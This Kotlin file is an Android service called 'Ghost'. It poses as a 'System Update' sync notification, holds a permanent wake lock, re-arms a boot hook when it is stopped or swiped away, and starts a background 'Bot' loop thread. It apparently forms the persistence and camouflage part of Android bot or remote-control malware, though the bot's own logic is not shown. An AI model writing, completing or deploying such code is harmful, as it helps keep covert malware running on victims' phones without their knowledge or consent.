package com.sys.upd

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.os.PowerManager

class Ghost : Service() {
    companion object {
        private const val ID = 1
        @Volatile var self: Ghost? = null

        fun up(c: Context) {
            val i = Intent(c, Ghost::class.java)
            runCatching {
                if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i)
                else c.startService(i)
            }
        }
    }

    private var lock: PowerManager.WakeLock? = null

    override fun onBind(i: Intent?): IBinder? = null

    private fun notif(): Notification {
        val b = if (Build.VERSION.SDK_INT >= 26) Notification.Builder(this, "sys")
                else @Suppress("DEPRECATION") Notification.Builder(this)
        return b.setSmallIcon(R.drawable.ic_notif)
            .setContentTitle("Sinkronisasi").setContentText("Konfigurasi sistem")
            .setOngoing(true).setOnlyAlertOnce(true).build()
    }

    private fun baseType(): Int = when {
        Build.VERSION.SDK_INT >= 34 -> ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
        Build.VERSION.SDK_INT >= 29 -> ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
        else -> 0
    }

    private fun push(t: Int) {
        if (Build.VERSION.SDK_INT >= 29) startForeground(ID, notif(), t)
        else startForeground(ID, notif())
    }

    fun promote(t: Int) = runCatching { push(baseType() or t) }
    fun demote() = runCatching { push(baseType()) }

    override fun onCreate() {
        super.onCreate()
        self = this
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_LOW)
            ch.setShowBadge(false)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
        push(baseType())
        lock = (getSystemService(POWER_SERVICE) as PowerManager)
            .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "g")
            .apply { setReferenceCounted(false); acquire() }
        Boot.arm(this)
        startBot()
    }

    private fun startBot() {
        if (!Cfg.ready(this) || Bot.run) return
        Thread { Bot.loop(this) }.apply { isDaemon = true }.start()
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        startBot(); Boot.arm(this)
        return START_STICKY
    }

    override fun onTaskRemoved(root: Intent?) { Boot.arm(this); super.onTaskRemoved(root) }

    override fun onDestroy() {
        self = null
        Bot.stop()
        runCatching { lock?.release() }
        super.onDestroy()
    }
}
